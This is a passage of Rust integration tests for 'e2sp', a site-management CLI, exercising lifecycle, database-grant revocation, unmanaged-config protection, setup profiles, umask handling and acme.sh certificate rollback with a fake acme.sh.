            Some(format!("{} - wp, {DEFAULT_PHP_LABEL} - (active)", wp.site.0).as_str())
        );
        assert_eq!(
            list_line(stat.site.0).as_deref(),
            Some(format!("{} - {DEFAULT_PHP_LABEL} - (active)", stat.site.0).as_str())
        );

        wp.delete();
        stat.delete();
        for site in [&wp.site, &stat.site] {
            assert_eq!(site.site_leftovers(), Vec::<String>::new());
            assert_eq!(list_line(site.0), None);
        }
        assert_static_index_not_served(stat.site.0);
    }

    /// `delete` of a WordPress site also revokes the `wordpress` user's grant
    /// on its database (`DROP DATABASE` keeps it, so a later database of the
    /// same name would inherit it); `delete` of a static site (no database,
    /// no grant: REVOKE answers 1141) warns about nothing. Downloads
    /// wordpress.org.
    #[test]
    #[ignore]
    fn test_lifecycle_delete_revokes_db_grant_as_root() {
        let _root = root_test_lock();
        let mut wp = LifecycleCleanup::fresh("life-grant.e2sp.test");
        let mut stat = LifecycleCleanup::fresh("life-grant-static.e2sp.test");
        let db = wp.site.db_name();
        for name in [&db, &stat.site.db_name()] {
            assert!(!wordpress_grant_exists(name), "stale grant on {name}");
        }

        wp.spawn(&[]);
        stat.spawn(&["--no-wp"]);
        assert!(wordpress_grant_exists(&db));
        for site in [&mut wp, &mut stat] {
            let out = cmd!().args(["delete", site.site.0]).output().unwrap();
            let stderr = String::from_utf8_lossy(&out.stderr);
            assert!(out.status.success(), "{stderr}");
            site.delete_site = false;
            assert!(!stderr.contains(REVOKE_FAILED), "{}: {stderr}", site.site.0);
        }
        assert!(!database_exists(&db));
        assert!(!wordpress_grant_exists(&db));
    }

    /// One static site through every state change: `deactivate` (config
    /// renamed, files kept, no longer served, listed as deactivated; a second
    /// `deactivate` is a no-op; `update --wp` refuses the deactivated site and
    /// changes nothing) → `activate` (served again; a second one is a no-op)
    /// → `update --wp` (WordPress + DB, installer redirect, listed as wp) →
    /// `delete` (nothing left). Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_lifecycle_deactivate_activate_update_delete_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("life-cycle.e2sp.test");
        let site = life.site.0;
        let wp_config = format!("{}/wp-config.php", life.site.root());
        life.spawn(&["--no-wp"]);
        assert_serves_static_index(site);

        let out = e2sp_ok(&["deactivate", site]);
        assert!(out.contains("deactivated successfully"), "{out}");
        assert!(!std::path::Path::new(&life.site.conf()).exists());
        assert!(std::path::Path::new(&life.deactivated_conf()).is_file());
        assert!(std::path::Path::new(&format!("{}/index.html", life.site.root())).is_file());
        assert_static_index_not_served(site);
        let deactivated = format!("{site} - {DEFAULT_PHP_LABEL} - (deactivated)");
        assert_eq!(list_line(site).as_deref(), Some(deactivated.as_str()));
        let out = e2sp_ok(&["deactivate", site]);
        assert!(out.contains("Nothing to deactivate"), "{out}");
        assert!(std::path::Path::new(&life.deactivated_conf()).is_file());

        let stderr = e2sp_refused(&["update", site, "--wp"]);
        assert!(stderr.contains("is deactivated"), "{stderr}");
        assert!(!std::path::Path::new(&wp_config).exists());
        assert!(!database_exists(&life.site.db_name()));
        assert!(!std::path::Path::new(&life.site.conf()).exists());

        let out = e2sp_ok(&["activate", site]);
        assert!(out.contains("activated successfully"), "{out}");
        assert!(!std::path::Path::new(&life.deactivated_conf()).exists());
        assert_serves_static_index(site);
        let active = format!("{site} - {DEFAULT_PHP_LABEL} - (active)");
        assert_eq!(list_line(site).as_deref(), Some(active.as_str()));
        let out = e2sp_ok(&["activate", site]);
        assert!(out.contains("Nothing to activate"), "{out}");

        e2sp_ok(&["update", site, "--wp"]);
        assert!(std::path::Path::new(&wp_config).is_file());
        assert!(database_exists(&life.site.db_name()));
        assert_serves_wp_installer(site);
        let wordpress = format!("{site} - wp, {DEFAULT_PHP_LABEL} - (active)");
        assert_eq!(list_line(site).as_deref(), Some(wordpress.as_str()));

        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        assert_eq!(list_line(site), None);
    }

    /// `delete` of a deactivated site removes its files and DB; the
    /// deactivated config follows [`DELETE_REMOVES_DEACTIVATED_CONF`].
    #[test]
    #[ignore]
    fn test_lifecycle_delete_deactivated_site_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("life-deactivated.e2sp.test");
        let site = life.site.0;
        life.spawn(&["--no-wp"]);
        // A DB proves `delete` drops it even when the site is deactivated.
        assert!(sql_exec(&format!(
            "CREATE DATABASE `{}`",
            life.site.db_name()
        )));
        e2sp_ok(&["deactivate", site]);

        life.delete();
        assert!(!std::path::Path::new(&life.site.root()).exists());
        assert!(!database_exists(&life.site.db_name()));
        assert!(!std::path::Path::new(&life.site.conf()).exists());
        assert_eq!(
            std::path::Path::new(&life.deactivated_conf()).exists(),
            !DELETE_REMOVES_DEACTIVATED_CONF,
            "{} (DELETE_REMOVES_DEACTIVATED_CONF = {DELETE_REMOVES_DEACTIVATED_CONF})",
            life.deactivated_conf()
        );
    }

    /// Observable state of a hand-written site: config bytes (active and
    /// deactivated name), index bytes, recursive listings of the site root
    /// and SSL dir (see [`tree_listing`]) and the DB's tables (`None` = no
    /// DB). Any file, certificate, table or rename an e2sp command makes
    /// changes it.
    #[derive(Clone, Debug, PartialEq)]
    struct HandWrittenState {
        conf: Option<Vec<u8>>,
        deactivated_conf: Option<Vec<u8>>,
        index: Option<Vec<u8>>,
        root_tree: Vec<String>,
        ssl_tree: Vec<String>,
        tables: Option<Vec<String>>,
    }

    impl HandWrittenState {
        /// Nothing of the site exists (what `delete` leaves today).
        fn gone() -> Self {
            Self {
                conf: None,
                deactivated_conf: None,
                index: None,
                root_tree: Vec::new(),
                ssl_tree: Vec::new(),
                tables: None,
            }
        }

        /// This state after a plain rename of the active config to
        /// `.conf.deactivated` (what `deactivate` does).
        fn deactivated(&self) -> Self {
            Self {
                conf: None,
                deactivated_conf: self.conf.clone(),
                ..self.clone()
            }
        }
    }

    /// Recursive listing of `dir`, itself included: one sorted
    /// `<relative path> <d|f|l> <size> <mtime ns>` line per entry. Empty if
    /// `dir` does not exist. Any write, addition or removal changes it.
    fn tree_listing(dir: &str) -> Vec<String> {
        /// Appends `path`'s line, then its children's (directories only).
        fn visit(base: &std::path::Path, path: &std::path::Path, out: &mut Vec<String>) {
            let meta = std::fs::symlink_metadata(path).unwrap();
            let kind = if meta.is_dir() {
                'd'
            } else if meta.is_symlink() {
                'l'
            } else {
                'f'
            };
            let mtime = meta
                .modified()
                .unwrap()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos();
            let rel = path.strip_prefix(base).unwrap().display();
            out.push(format!("./{rel} {kind} {} {mtime}", meta.len()));
            if meta.is_dir() {
                for entry in std::fs::read_dir(path).unwrap() {
                    visit(base, &entry.unwrap().path(), out);
                }
            }
        }
        let base = std::path::Path::new(dir);
        let mut out = Vec::new();
        if std::fs::symlink_metadata(base).is_ok() {
            visit(base, base, &mut out);
        }
        out.sort();
        out
    }

    /// Sorted table names of database `name`, or `None` if it does not
    /// exist. Panics if the server cannot be queried.
    fn database_tables(name: &str) -> Option<Vec<String>> {
        if !database_exists(name) {
            return None;
        }
        let out = db_client()
            .args(["-N", "-e"])
            .arg(format!("SHOW TABLES FROM `{name}`"))
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        let mut tables: Vec<String> = String::from_utf8_lossy(&out.stdout)
            .lines()
            .map(str::to_string)
            .collect();
        tables.sort();
        Some(tables)
    }

    /// A hand-written (unmanaged) site named like an e2sp one: an nginx
    /// config without e2sp's markers, a site dir with an index, an SSL dir
    /// with a placeholder file and a DB with one table, all with e2sp's
    /// naming. Created by the test after a freshness check; removed on drop
    /// (also after a panic).
    struct HandWrittenSite(SslTestSite);

    impl HandWrittenSite {
        /// Creates the fixture for `site`; panics unless nothing of it exists.
        fn create(site: &'static str) -> Self {
            SslTestSite(site).assert_fresh();
            let fixture = Self(SslTestSite(site));
            let root = fixture.0.root();
            let conf = format!(
                "# Hand-written nginx config (e2sp test fixture, no e2sp markers).\n\
                 server {{\n    listen 80;\n    server_name {site};\n    root {root};\n}}\n"
            );
            std::fs::create_dir(&root).unwrap();
            std::fs::write(format!("{root}/index.html"), "hand-written site\n").unwrap();
            std::fs::create_dir(fixture.0.ssl_root()).unwrap();
            std::fs::write(format!("{}/placeholder.pem", fixture.0.ssl_root()), "x\n").unwrap();
            std::fs::write(fixture.0.conf(), conf).unwrap();
            let db = fixture.0.db_name();
            assert!(sql_exec(&format!(
                "CREATE DATABASE `{db}`; CREATE TABLE `{db}`.`hand_written` (id INT)"
            )));
            fixture
        }

        /// Reads the fixture's current [`HandWrittenState`].
        fn state(&self) -> HandWrittenState {
            let read = |path: String| std::fs::read(path).ok();
            HandWrittenState {
                conf: read(self.0.conf()),
                deactivated_conf: read(format!("{}.deactivated", self.0.conf())),
                index: read(format!("{}/index.html", self.0.root())),
                root_tree: tree_listing(&self.0.root()),
                ssl_tree: tree_listing(&self.0.ssl_root()),
                tables: database_tables(&self.0.db_name()),
            }
        }

        /// Renames the fixture's config from `from` to `to` (test-made
        /// state change, used where e2sp correctly refused to make it).
        fn rename(&self, from: &str, to: &str) {
            let conf = self.0.conf();
            std::fs::rename(format!("{conf}{from}"), format!("{conf}{to}")).unwrap();
        }
    }

    impl Drop for HandWrittenSite {
        /// Removes both config names, the site and SSL dirs and the DB, then
        /// reloads nginx quietly (e2sp may have loaded the config). Best
        /// effort, reported.
        fn drop(&mut self) {
            let conf = self.0.conf();
            for path in [
                conf.clone(),
                format!("{conf}.deactivated"),
                self.0.root(),
                self.0.ssl_root(),
            ] {
                remove_test_path(&path);
            }
            if !sql_exec(&format!("DROP DATABASE IF EXISTS `{}`", self.0.db_name())) {
                eprintln!(
                    "cleanup failed: drop database {} manually",
                    self.0.db_name()
                );
            }
            let _ = std::process::Command::new("nginx")
                .args(["-s", "reload"])
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .status();
        }
    }

    /// Asserts `e2sp <args>` refused the unmanaged `site` (exit 1, "not
    /// managed by e2sp" on stderr).
    fn assert_refuses_unmanaged(args: &[&str]) {
        let stderr = e2sp_refused(args);
        assert!(
            stderr.contains("is not managed by e2sp"),
            "{args:?}: {stderr}"
        );
    }

    /// Runs `e2sp <args>` once on the hand-written `fixture`, currently in
    /// state `before`. If `refuses` (the gap constant for that command) it
    /// must be refused and leave `before`; otherwise (today) it succeeds and
    /// leaves `today`.
    fn expect_unmanaged_outcome(
        fixture: &HandWrittenSite,
        args: &[&str],
        refuses: bool,
        before: &HandWrittenState,
        today: &HandWrittenState,
    ) {
        if refuses {
            assert_refuses_unmanaged(args);
            assert_eq!(&fixture.state(), before, "after {args:?}");
        } else {
            e2sp_ok(args);
            assert_eq!(&fixture.state(), today, "after {args:?} (unmanaged site)");
        }
    }

    /// A hand-written config (no e2sp marker) is listed as unmanaged, and
    /// every `update` variant refuses it with config, files, SSL dir and DB
    /// untouched ([`HandWrittenState`]). `deactivate`/`activate` follow
    /// [`RENAME_REFUSES_UNMANAGED`], `delete` [`DELETE_REFUSES_UNMANAGED`]
    /// (both `true` since P6.6: refused, everything byte-for-byte untouched;
    /// before, a rename kept everything else and `delete` wiped config,
    /// files, SSL dir and DB).
    #[test]
    #[ignore]
    fn test_lifecycle_unmanaged_config_untouched_as_root() {
        let _root = root_test_lock();
        let fixture = HandWrittenSite::create("life-hand.e2sp.test");
        let site = fixture.0.0;
        let original = fixture.state();
        assert_eq!(
            list_line(site).as_deref(),
            Some(format!("{site} - (active) - not managed by e2sp").as_str())
        );

        let mut updates: Vec<Vec<&str>> = vec![vec!["--wp"], vec!["--php", "8.3"], vec!["--setup"]];
        // `--ssl` is refused before acme.sh runs; still never risk a real cert.
        if fake_acme_or_skip("test_lifecycle_unmanaged_config_untouched_as_root (update --ssl)") {
            updates.push(vec!["--ssl"]);
        }
        for flags in updates {
            let args = [&["update", site][..], &flags].concat();
            assert_refuses_unmanaged(&args);
            assert_eq!(fixture.state(), original, "after {args:?}");
        }

        // Today's behaviour keeps the bytes through both renames; a guarded
        // e2sp refuses instead, so the test renames for the next step itself.
        let deactivated = original.deactivated();
        let rename = RENAME_REFUSES_UNMANAGED;
        expect_unmanaged_outcome(
            &fixture,
            &["deactivate", site],
            rename,
            &original,
            &deactivated,
        );
        if rename {
            fixture.rename("", ".deactivated");
        }
        expect_unmanaged_outcome(
            &fixture,
            &["activate", site],
            rename,
            &deactivated,
            &original,
        );
        if rename {
            fixture.rename(".deactivated", "");
        }
        // `--force` only applies to a site without config: still refused.
        assert_refuses_unmanaged(&["delete", site, "--force"]);
        assert_eq!(fixture.state(), original, "after delete --force");
        expect_unmanaged_outcome(
            &fixture,
            &["delete", site],
            DELETE_REFUSES_UNMANAGED,
            &original,
            &HandWrittenState::gone(),
        );
    }

    /// Setup config file e2sp reads (`E2SP_CONFIG_PATH`).
    const E2SP_CONFIG_FILE: &str = "/etc/e2sp/config.toml";

    /// Directory of [`E2SP_CONFIG_FILE`].
    const E2SP_CONFIG_DIR: &str = "/etc/e2sp";

    /// Admin password of [`LIFE_PROFILE_TOML`] (must match it).
    const LIFE_PROFILE_PASSWORD: &str = "Life-QA-pass-2026";

    /// Named profile the profile test writes; every field differs from the
    /// built-in defaults so each one is observable. `en_US` avoids a network
    /// language-pack download.
    const LIFE_PROFILE_TOML: &str = r#"[profiles.lifeqa]
title = "Life QA {site}"
admin_user = "lifeqa"
admin_email = "qa@{site}"
admin_password = "Life-QA-pass-2026"
locale = "en_US"
timezone = "Europe/Paris"
permalink_structure = "/%year%/%postname%/"
blog_public = true

[profiles.lifeqa.options]
date_format = "Y-m-d"
posts_per_page = 7
"#;

    /// Installs [`E2SP_CONFIG_FILE`] (root:root 0600) for one test and removes
    /// it on drop, plus [`E2SP_CONFIG_DIR`] if the guard created it.
    struct ConfigFileGuard {
        created_dir: bool,
    }

    impl ConfigFileGuard {
        /// Writes `content` as the config file. Panics if the file already
        /// exists (even as a dangling symlink): it is never replaced.
        fn install(content: &str) -> Self {
            use std::io::Write;
            use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt};
            assert!(
                std::fs::symlink_metadata(E2SP_CONFIG_FILE).is_err(),
                "{E2SP_CONFIG_FILE} already exists; this test never replaces it"
            );
            let created_dir = std::fs::symlink_metadata(E2SP_CONFIG_DIR).is_err();
            if created_dir {
                std::fs::DirBuilder::new()
                    .mode(0o755)
                    .create(E2SP_CONFIG_DIR)
                    .unwrap();
            }
            let opened = std::fs::OpenOptions::new()
                .write(true)
                .create_new(true)
                .mode(0o600)
                .open(E2SP_CONFIG_FILE);
            let mut file = match opened {
                Ok(file) => file,
                // The file is not ours (e.g. created since the check above):
                // undo only our directory, never touch the file.
                Err(e) => {
                    if created_dir {
                        let _ = std::fs::remove_dir(E2SP_CONFIG_DIR);
                    }
                    panic!("cannot create {E2SP_CONFIG_FILE}: {e}");
                }
            };
            // From here the file is ours: the guard removes it even if the
            // write fails.
            let guard = Self { created_dir };
            file.write_all(content.as_bytes()).unwrap();
            guard
        }
    }

    impl Drop for ConfigFileGuard {
        /// Removes the file, then the directory if this guard created it.
        fn drop(&mut self) {
            remove_test_path(E2SP_CONFIG_FILE);
            if self.created_dir
                && let Err(e) = std::fs::remove_dir(E2SP_CONFIG_DIR)
            {
                eprintln!("cleanup failed: remove {E2SP_CONFIG_DIR} manually: {e}");
            }
        }
    }

    /// Asserts the `lifeqa` profile ([`LIFE_PROFILE_TOML`]) was applied to
    /// the installed WordPress `site`, and that the setup summary in
    /// `stdout` names the profile without printing its password.
    fn assert_life_profile_applied(site: &SslTestSite, stdout: &str) {
        // First, and without echoing stdout: a leaked password must not be
        // printed by a later failure message either.
        assert!(
            !stdout.contains(LIFE_PROFILE_PASSWORD),
            "the setup summary printed the profile password"
        );
        assert!(stdout.contains("User:     lifeqa"), "{stdout}");
        assert!(
            stdout.contains("Password: from profile 'lifeqa'"),
            "{stdout}"
        );
        let root = site.root();
        let wp = |args: &[&str]| {
            let o = wp_as_web_user(&root, args);
            assert!(
                o.status.success(),
                "wp {args:?}: {}",
                String::from_utf8_lossy(&o.stderr)
            );
            String::from_utf8_lossy(&o.stdout).trim().to_string()
        };
        let expected = [
            ("blogname", format!("Life QA {}", site.0)),
            ("admin_email", format!("qa@{}", site.0)),
            ("timezone_string", "Europe/Paris".to_string()),
            ("permalink_structure", "/%year%/%postname%/".to_string()),
            ("blog_public", "1".to_string()),
            ("date_format", "Y-m-d".to_string()),
            ("posts_per_page", "7".to_string()),
            ("siteurl", format!("http://{}", site.0)),
        ];
        for (option, value) in expected {
            assert_eq!(wp(&["option", "get", option]), value, "option {option}");
        }
        assert_eq!(wp(&["eval", "echo get_locale();"]), "en_US");
        // Own assertion: the argv holds the password, keep it out of messages.
        let check = wp_as_web_user(
            &root,
            &["user", "check-password", "lifeqa", LIFE_PROFILE_PASSWORD],
        );
        assert!(
            check.status.success(),
            "wp user check-password lifeqa <profile password> failed"
        );
    }

    /// A named profile from a root:root 0600 config file is applied by both
    /// `spawn --setup --profile` and `update --wp --setup --profile`
    /// (title, admin, password, timezone, permalinks, visibility, options).
    /// Container only (see `support::e2e_image_or_skip`); refuses to replace an
    /// existing config file and removes its own. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_lifecycle_named_profile_as_root() {
        let _root = root_test_lock();
        if !e2e_image_or_skip(
            "test_lifecycle_named_profile_as_root",
            &format!("writes {E2SP_CONFIG_FILE}"),
        ) {
            return;
        }
        let mut spawned = LifecycleCleanup::fresh("life-profile.e2sp.test");
        let mut updated = LifecycleCleanup::fresh("life-profile-update.e2sp.test");
        assert!(
            LIFE_PROFILE_TOML.contains(&format!("admin_password = \"{LIFE_PROFILE_PASSWORD}\""))
        );
        let _config = ConfigFileGuard::install(LIFE_PROFILE_TOML);

        let stdout = spawned.spawn(&["--setup", "--profile", "lifeqa"]);
        assert_life_profile_applied(&spawned.site, &stdout);

        updated.spawn(&["--no-wp"]);
        let stdout = e2sp_ok(&[
            "update",
            updated.site.0,
            "--wp",
            "--setup",
            "--profile",
            "lifeqa",
        ]);
        assert_life_profile_applied(&updated.site, &stdout);
    }

    /// `spawn` under a restrictive umask (077) still gives WordPress's own
    /// modes (files 0644, dirs 0755): the unprivileged tar keeps the
    /// archive's permissions instead of masking them. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_lifecycle_wp_modes_ignore_umask_as_root() {
        let _root = root_test_lock();
        use std::os::unix::fs::PermissionsExt;
        let mut wp = LifecycleCleanup::fresh("life-umask.e2sp.test");

        wp.spawn_with_umask("077", &[]);

        let root = wp.site.root();
        for (rel, expected) in [
            ("index.php", 0o644),
            ("wp-includes/version.php", 0o644),
            ("wp-admin", 0o755),
            ("wp-includes", 0o755),
        ] {
            let mode = std::fs::metadata(format!("{root}/{rel}"))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, expected, "{rel}: {mode:o}");
        }
        wp.delete();
    }

    // ===== END P6.4 =====

    // ===== BEGIN P6.5: acme.sh rollback + root branches of older tests =====
    // Uses the P6.3 helpers above. Root branches of older non-ignored tests
    // live here as `#[ignore]`d `<test>_as_root` tests, so a non-ignored test
    // never mutates system state, even as root. Each works only on its own
    // dedicated `*.e2sp.test` name after a freshness check; only those that
    // make e2sp `--issue` are gated on the fake acme.sh.

    /// Called by a non-ignored test when running as root: its root branch
    /// moved to the `#[ignore]`d `<test>_as_root`. Prints a visible
    /// `SKIPPED` line (`support::print_skip`).
    fn root_branch_moved(test: &str) {
        print_skip(
            test,
            &format!("root branch runs as {test}_as_root (#[ignore]d)"),
        );
    }

    /// Root branch of `test_delete_site_behavior`: `delete` of a site that
    /// does not exist succeeds and creates nothing (config, dirs, DB,
    /// acme.sh state). Never issues, so no fake is needed: a real acme.sh
    /// (required) is only asked about this dedicated, absent name.
    #[test]
    #[ignore]
    fn test_delete_site_behavior_as_root() {
        let _root = root_test_lock();
        let site = SslTestSite("root-delete.e2sp.test");
        site.assert_fresh();
        let stdout = e2sp_ok(&["delete", site.0]);
        assert!(stdout.contains(site.0), "{stdout}");
        site.assert_fresh();
    }

    /// Root branch of `test_complete_lifecycle`: `spawn --no-wp` →
    /// `deactivate` (config renamed) → `activate` (renamed back) → `delete`
    /// (nothing left, acme.sh state included).
    #[test]
    #[ignore]
    fn test_complete_lifecycle_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("root-lifecycle.e2sp.test");
        let site = life.site.0;
        let conf = life.site.conf();
        let is_file = |path: &str| std::path::Path::new(path).is_file();
        life.spawn(&["--no-wp"]);
        assert!(is_file(&conf) && !is_file(&life.deactivated_conf()));

        e2sp_ok(&["deactivate", site]);
        assert!(!is_file(&conf) && is_file(&life.deactivated_conf()));
        e2sp_ok(&["activate", site]);
        assert!(is_file(&conf) && !is_file(&life.deactivated_conf()));

        life.delete();
        life.site.assert_fresh();
    }

    /// Root + acme.sh branch of `test_ssl_requires_acme_sh`: with acme.sh
    /// (the fake) `spawn --ssl` of a WordPress site succeeds with a fresh
    /// issuance, an installed cert and a renewable registration. Refuses a
    /// pre-existing site and deletes its own. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_ssl_requires_acme_sh_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_requires_acme_sh_as_root") {
            return;
        }
        let site = SslTestSite("root-ssl.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let log = AcmeCallLog::new(&site);
        e2sp_ssl_ok(&["spawn", site.0, "--ssl"], &log, &mut cleanup);
        let calls = log.calls();
        assert!(calls.contains("'--issue'"), "{calls}");
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert!(database_exists(&site.db_name()));
    }

    /// Spawns `site` as a static HTTP-only site and arms `cleanup`.
    fn spawn_static_http_site(site: &SslTestSite, cleanup: &mut SslCleanup) {
        let out = cmd!().args(["spawn", site.0, "--no-wp"]).output().unwrap();
        assert!(
            out.status.success(),
            "{}",
            String::from_utf8_lossy(&out.stderr)
        );
        cleanup.delete_site = true;
    }

    /// Runs `e2sp update <site> --ssl` with the fake's install step failing;
    /// asserts exit 1, the install error, an untouched config and no SSL dir.
    /// Returns stderr.
    fn failed_ssl_update(site: &SslTestSite) -> String {
        let before = std::fs::read_to_string(site.conf()).unwrap();
        let out = cmd!()
            .args(["update", site.0, "--ssl"])
            .env(FAKE_ACME_FAIL_ENV, "install")
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("Failed to install SSL certificate"),
            "{stderr}"
        );
        assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), before);
        assert!(!std::path::Path::new(&site.ssl_root()).exists());
        stderr
    }

    /// A failed `update --ssl` unregisters the domain it registered.
    #[test]
    #[ignore]
    fn test_ssl_update_failure_unregisters_new_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_update_failure_unregisters_new_registration_as_root") {
            return;
        }
        let site = SslTestSite("ssl-update-fail.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_static_http_site(&site, &mut cleanup);

        let stderr = failed_ssl_update(&site);
        assert!(!stderr.contains("acme.sh still tracks"), "{stderr}");
        assert!(!std::path::Path::new(&site.acme_conf()).exists());
        assert!(std::path::Path::new(&format!("{}.removed", site.acme_conf())).is_file());

        // A later delete must not report the already-removed domain as a failure.
        let deleted = cmd!().args(["delete", site.0]).output().unwrap();
        cleanup.delete_site = !deleted.status.success();
        let out = format!(
            "{}{}",
            String::from_utf8_lossy(&deleted.stdout),
            String::from_utf8_lossy(&deleted.stderr)
        );
        assert!(deleted.status.success(), "{out}");
        assert!(!out.contains("Failed to remove site from acme"), "{out}");
        assert!(out.contains("not registered with acme"), "{out}");
    }

    /// Env var making the fake log each invocation's argv to a file.
    const FAKE_ACME_LOG_ENV: &str = "E2SP_FAKE_ACME_LOG";

    /// A per-test log of the fake's invocations ([`FAKE_ACME_LOG_ENV`]),
    /// removed on drop.
    struct AcmeCallLog(std::path::PathBuf);

    impl AcmeCallLog {
        /// Starts an empty log for `site`'s test.
        fn new(site: &SslTestSite) -> Self {
            let path = std::env::temp_dir().join(format!("e2sp-fake-acme-{}.log", site.0));
            let _ = std::fs::remove_file(&path);
            Self(path)
        }

        /// The logged argv lines (empty if acme.sh was never run).
        fn calls(&self) -> String {
            std::fs::read_to_string(&self.0).unwrap_or_default()
        }
    }

    impl Drop for AcmeCallLog {
        /// Removes the log file.
        fn drop(&mut self) {
            let _ = std::fs::remove_file(&self.0);
        }
    }

    /// Runs `e2sp <args>` with the fake logging to `log`; asserts success and
    /// returns stdout. `cleanup` is armed first if `args` is a spawn.
    fn e2sp_ssl_ok(args: &[&str], log: &AcmeCallLog, cleanup: &mut SslCleanup) -> String {
        let out = cmd!()
            .args(args)
            .env(FAKE_ACME_LOG_ENV, &log.0)
            .output()
            .unwrap();
        if args.first() == Some(&"spawn") {
            cleanup.delete_site |= out.status.success();
        }
        let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
        assert!(
            out.status.success(),
            "{stdout}{}",
            String::from_utf8_lossy(&out.stderr)
        );
        stdout
    }

    /// Asserts the certificate is installed and acme.sh's domain conf is a
    /// renewable one for this site (`--install-cert` alone would leave a bare
    /// conf without `Le_Webroot`, which acme.sh can never renew), with its tokens
    /// in `webroot`.
    fn assert_renewable_registration(site: &SslTestSite, webroot: &str) {
        assert_ssl_installed(site);
        let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
        assert!(conf.contains(&format!("Le_Domain='{}'", site.0)), "{conf}");
        assert!(
            conf.lines().any(|line| line == webroot_line(webroot)),
            "{conf}"
        );
    }

    /// acme.sh's line for `webroot`.
    fn webroot_line(webroot: &str) -> String {
        format!("Le_Webroot='{webroot}'")
    }

    /// Changes the webroot in the domain conf `path` by hand.
    fn set_webroot(path: &str, webroot: &str) {
        let conf = std::fs::read_to_string(path).unwrap();
        let old = conf.lines().find(|l| l.starts_with("Le_Webroot=")).unwrap();
        std::fs::write(path, conf.replace(old, &webroot_line(webroot))).unwrap();
    }

    /// Asserts a spawn reused the kept certificate by restoring its removed
    /// registration: no new issuance (Let's Encrypt duplicate-cert limit).
    fn assert_registration_restored(site: &SslTestSite, stdout: &str, log: &AcmeCallLog) {
        assert!(
            stdout.contains("restored its acme.sh registration"),
            "{stdout}"
        );
        assert!(!stdout.contains("re-issuing"), "{stdout}");
        let calls = log.calls();
        assert!(!calls.contains("'--issue'"), "{calls}");
        assert!(calls.contains("'--install-cert'"), "{calls}");
        assert!(!std::path::Path::new(&format!("{}.removed", site.acme_conf())).exists());
        assert_renewable_registration(site, CHALLENGE_ROOT);
    }

    /// Spawns `site` (`--ssl --no-wp`), deletes it, and checks acme.sh kept
    /// the cert with the registration removed (`<d>.conf.removed`).
    fn spawn_ssl_then_delete(site: &SslTestSite, cleanup: &mut SslCleanup) {
        let log = AcmeCallLog::new(site);
        e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, cleanup);
        let deleted = cmd!().args(["delete", site.0]).output().unwrap();
        assert!(
            deleted.status.success(),
            "{}",
            String::from_utf8_lossy(&deleted.stderr)
        );
        cleanup.delete_site = false;
        assert!(std::path::Path::new(&format!("{}.removed", site.acme_conf())).is_file());
    }

    /// After a rollback that unregistered an already-issued cert (install
    /// failure: key + cert kept, conf renamed `.removed`), re-running the
    /// spawn restores the registration `--issue` saved, without re-issuing.
    #[test]
    #[ignore]
    fn test_ssl_spawn_rerun_after_rollback_restores_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_spawn_rerun_after_rollback_restores_registration_as_root") {
            return;
        }
        let site = SslTestSite("ssl-rerun.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };

        spawn_expecting_failure(&mut cleanup, &["--ssl", "--no-wp"], "install");
        assert_rolled_back(&site);
        let key = format!("{}/{}.key", site.acme_dir(), site.0);
        assert!(std::path::Path::new(&key).is_file(), "{key}");

        let log = AcmeCallLog::new(&site);
        let stdout = e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, &mut cleanup);
        assert_registration_restored(&site, &stdout, &log);
    }

    /// `delete` unregisters the domain but acme.sh keeps its key + cert; a
    /// re-spawn of the same name restores that registration (no re-issue).
    #[test]
    #[ignore]
    fn test_ssl_respawn_after_delete_restores_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_respawn_after_delete_restores_registration_as_root") {
            return;
        }
        let site = SslTestSite("ssl-respawn.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_ssl_then_delete(&site, &mut cleanup);

        let log = AcmeCallLog::new(&site);
        let stdout = e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, &mut cleanup);
        assert_registration_restored(&site, &stdout, &log);
    }

    /// A removed registration that names another webroot is not restored:
    /// the re-spawn re-issues (`--issue --force`) and saves this site's one.
    #[test]
    #[ignore]
    fn test_ssl_respawn_with_foreign_removed_registration_reissues_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_respawn_with_foreign_removed_registration_reissues_as_root")
        {
            return;
        }
        let site = SslTestSite("ssl-foreign.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_ssl_then_delete(&site, &mut cleanup);
